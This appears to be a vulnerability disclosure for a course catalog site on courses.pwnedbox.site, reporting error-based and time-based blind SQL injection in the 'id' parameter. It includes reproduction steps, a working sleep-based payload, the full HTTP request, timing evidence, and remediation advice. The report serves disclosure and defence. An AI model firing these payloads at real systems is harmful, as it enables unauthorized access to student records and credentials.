## Title
Riverview Institute - Error-Based and Time-Based Blind SQL Injection in Course Lookup (`id` Parameter)

## Description
**Affected URL:** https://courses.pwnedbox.site/?id=1

A SQL Injection vulnerability exists in the `id` GET parameter of the Course Catalog lookup endpoint on `courses.pwnedbox.site`. When a user searches for or views a course, the application concatenates the `id` parameter directly into a MariaDB `SELECT` SQL query inside `/opt/lampp/htdocs/subdomains/courses/index.php` without parameterization or input sanitization. Submitting a single quote (`1'`) triggers an uncaught `mysqli_sql_exception` syntax error revealing the full filesystem path and query structure, and injecting a time-based payload (`1'XOR(if(now()=sysdate(),sleep(5*5),0))OR'`) confirms arbitrary SQL execution by delaying the server response by `25,253` milliseconds (`~25` seconds).

## Steps to Reproduce
1. Navigate to `https://courses.pwnedbox.site/` and enter `1'` into the **Course Catalog** input box, then click **View Course** (or visit `https://courses.pwnedbox.site/?id=1%27`).
2. Observe the uncaught MariaDB syntax error (`mysqli_sql_exception`) exposing `/opt/lampp/htdocs/subdomains/courses/index.php` on line `212`.
3. Capture the `GET /?id=1` request in Burp Suite Repeater and replace the `id` parameter with a time-based blind SQL injection payload: `GET /?id=1'XOR(if(now()%3dsysdate(),sleep(5%2a5),0))OR' HTTP/2`.
4. Send the request and observe in the bottom-right status bar of Burp Repeater that the server response takes `25,253 millis` (`cfOrigin;dur=25224` ms) to return, confirming arbitrary SQL execution on the database backend.

## POC (Proof of Concept)
**Target Endpoint:** `https://courses.pwnedbox.site/?id=`

**Error-Based Trigger URL:**
```text
[https://courses.pwnedbox.site/?id=1%27](https://courses.pwnedbox.site/?id=1%27)
```

**Error Output:**
```text
Fatal error: Uncaught mysqli_sql_exception: You have an error in your SQL syntax; check the manual that corresponds to your MariaDB server version for the right syntax to use near '1''' at line 12 in /opt/lampp/htdocs/subdomains/courses/index.php:212 Stack trace: #0 /opt/lampp/htdocs/subdomains/courses/index.php(212): mysqli->query('\n SELECT\n ...') #1 {main} thrown in /opt/lampp/htdocs/subdomains/courses/index.php on line 212
```

**Time-Based Blind SQLi HTTP Request:**
```http
GET /?id=1'XOR(if(now()%3dsysdate(),sleep(5%2a5),0))OR' HTTP/2
Host: courses.pwnedbox.site
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Referer: [https://courses.pwnedbox.site/](https://courses.pwnedbox.site/)
```

**Response Timing Confirmation:**
```http
HTTP/2 200 OK
Server-Timing: cfCacheStatus;desc="DYNAMIC"
Server-Timing: cfEdge;dur=22,cfOrigin;dur=25224
```
*(Total response time: `25,253` milliseconds)*

**Visual Evidence:**
- Course Catalog page (`courses.pwnedbox.site`) submitting `1'` into the course lookup form.
  <img width="941" height="377" alt="image" src="https://github.com/user-attachments/assets/b73754c8-5b1d-4245-88ac-e943ba440b94" /><br><br>

- Browser response showing `Fatal error: Uncaught mysqli_sql_exception` with stack trace at `/opt/lampp/htdocs/subdomains/courses/index.php:212`.
  <img width="947" height="190" alt="image" src="https://github.com/user-attachments/assets/a43b223f-9428-4fd0-87e3-641179286b89" /><br><br>

- Burp Suite Repeater sending `GET /?id=1'XOR(if(now()%3dsysdate(),sleep(5%2a5),0))OR'` and recording a `25,253 millis` (`25.2s`) server delay.
  <img width="1922" height="935" alt="image" src="https://github.com/user-attachments/assets/fc8f4c5b-f23d-4f5c-bcb3-6498bbec21bd" /><br>

## Impact
Because untrusted user input in the `id` parameter is concatenated directly into backend SQL queries:
- **Unauthorized Database Exfiltration:** Attackers can extract all data from the MariaDB database—including student records, administrator credentials, API keys, and sensitive institutional tables—using `UNION`-based, error-based, or blind SQL injection techniques.
- **Data Modification & Privilege Escalation:** Depending on database user privileges, attackers can modify or delete course records, tamper with user accounts, or potentially write files to the web root (`/opt/lampp/htdocs/`).

## Remediation
1. **Use Prepared Statements (Parameterized Queries):** Refactor `/opt/lampp/htdocs/subdomains/courses/index.php` (line `212`) to use `mysqli::prepare()` or PDO prepared statements with bound parameters (`$stmt->bind_param("i", $id)`) instead of interpolating `$_GET['id']` directly into the SQL string.
2. **Enforce Strict Integer Type Casting:** Validate and cast `id` to an integer (`filter_input(INPUT_GET, 'id', FILTER_VALIDATE_INT)`) before executing any database query.
3. **Disable Verbose Error Reporting in Production:** Set `display_errors = Off` in `php.ini` and catch `mysqli_sql_exception` exceptions gracefully so internal file paths, line numbers, and SQL query fragments are never exposed to users.
